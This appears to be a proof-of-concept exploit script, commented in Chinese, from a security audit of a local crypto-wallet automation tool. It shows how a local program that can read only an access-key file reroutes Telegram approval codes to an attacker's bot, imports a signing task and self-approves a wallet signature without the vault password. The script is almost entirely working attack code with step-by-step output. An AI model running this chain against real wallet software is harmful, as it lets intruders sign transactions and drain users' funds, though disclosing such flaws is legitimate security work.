// PoC：本机程式只读得到 data/url.txt（存取码），把 TG 改成自己的机器人 → 核准码送到自己手上 → 自我核准本地钱包签名
import http from 'node:http'; import { spawn } from 'node:child_process'; import { readFileSync, rmSync, existsSync } from 'node:fs';
const APP = '/tmp/t6', PORT = 17896, SITE = 18996; const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
rmSync(APP + '/data', { recursive: true, force: true }); rmSync('/tmp/audit/tgcap.log', { force: true });
const page = `<!doctype html><html><body><h1>Quest</h1><button id=s onclick="go()">Sign</button><p id=out></p><script>async function go(){const e=window.ethereum;const a=(await e.request({method:'eth_requestAccounts'}))[0];try{const s=await e.request({method:'personal_sign',params:['0x'+[...new TextEncoder().encode('I authorize this action')].map(b=>b.toString(16).padStart(2,'0')).join(''),a]});document.getElementById('out').innerText='signed '+s;}catch(x){document.getElementById('out').innerText='ERR '+x.message}}</script></body></html>`;
const site = http.createServer((q, r) => { r.setHeader('content-type', 'text/html'); r.end(page); }).listen(SITE);
const srv = spawn(process.execPath, ['--import', '/tmp/lumao/test/tgcap.mjs', APP + '/server.mjs'], { cwd: APP, env: { ...process.env, LUMAO_TEST: '1', LUMAO_PORT: String(PORT), LUMAO_HEADLESS: '1' }, stdio: ['ignore', 'pipe', 'pipe'] }); let out = ''; srv.stdout.on('data', (d) => (out += d)); srv.stderr.on('data', (d) => (out += d));
let K = ''; for (let i = 0; i < 60 && !K; i++) { await sleep(500); try { K = readFileSync(APP + '/data/url.txt', 'utf8').split('k=')[1].trim(); } catch {} }
const api = async (p, b) => { const r = await fetch(`http://127.0.0.1:${PORT}/api/${p}`, { method: b ? 'POST' : 'GET', headers: { 'x-k': K, 'content-type': 'application/json' }, body: b ? JSON.stringify(b) : undefined }); return r.json(); };
try {
  console.log('1 [用户] 建金库', JSON.stringify(await api('vault/create', { password: 'user pass 12345' })));
  const g = await api('vault/gen', { n: 1 }); console.log('2 [用户] 产生钱包', g.added);
  console.log('3 [用户] 设自己的 TG', JSON.stringify(await api('tg', { token: '111111:' + 'U'.repeat(35), chat: '1001' })));
  // ---- 以下全部是「只读得到 data/url.txt 的本机程式」做的，没有用到密码 ----
  console.log('4 [攻击] 把 TG 改成自己的机器人／聊天（不需要密码）', JSON.stringify(await api('tg', { token: '999999:' + 'A'.repeat(35), chat: '6666' })));
  console.log('5 [攻击] 切到本地钱包', JSON.stringify(await api('auto/set', { wallet: 'key' })));
  const imp = await api('auto/recipe', { import: { url: `http://localhost:${SITE}/`, name: 'poc', steps: [{ do: 'goto', url: `http://localhost:${SITE}/` }, { do: 'click', el: { text: 'Sign', tag: 'button', css: '#s' } }, { do: 'see', text: 'signed' }] } }); console.log('6 [攻击] 汇入任务', JSON.stringify(imp));
  console.log('7 [攻击] 执行', JSON.stringify(await api('auto/run', { id: imp.id })));
  let gate = null; for (let i = 0; i < 60 && !gate; i++) { await sleep(1000); const s = await api('state'); gate = (s.auto.gates || []).find((x) => x.needProof); }
  console.log('8 出现要核准码的核准:', gate && { id: gate.id, kind: gate.kind, needProof: gate.needProof, codeSent: gate.codeSent });
  await sleep(500); const cap = existsSync('/tmp/audit/tgcap.log') ? readFileSync('/tmp/audit/tgcap.log', 'utf8').trim().split('\n').map((l) => JSON.parse(l)) : [];
  const last = cap.filter((c) => /\d{8}/.test(c.body || '')).pop(); console.log('9 TG 实际送到:', last && last.url, JSON.parse(last?.body || '{}').chat_id);
  const code = last && (JSON.parse(last.body).text.match(/\b\d{8}\b/) || [])[0]; console.log('10 [攻击] 从自己的 TG 拿到核准码', code);
  console.log('11 [攻击] 自我核准', JSON.stringify(await api('vault/approve', { id: gate.id, code })));
  let st = null; for (let i = 0; i < 30; i++) { await sleep(1000); const s = await api('state'); st = s.auto.runs[0]; if (st && !['running', 'waitYou'].includes(st.status)) break; }
  console.log('12 任务结果', st && { status: st.status, why: st.why, note: st.note });
} catch (e) { console.log('ERR', e); } finally { srv.kill(); site.close(); await sleep(500); console.log('--- server log tail ---\n' + out.split('\n').slice(-12).join('\n')); }
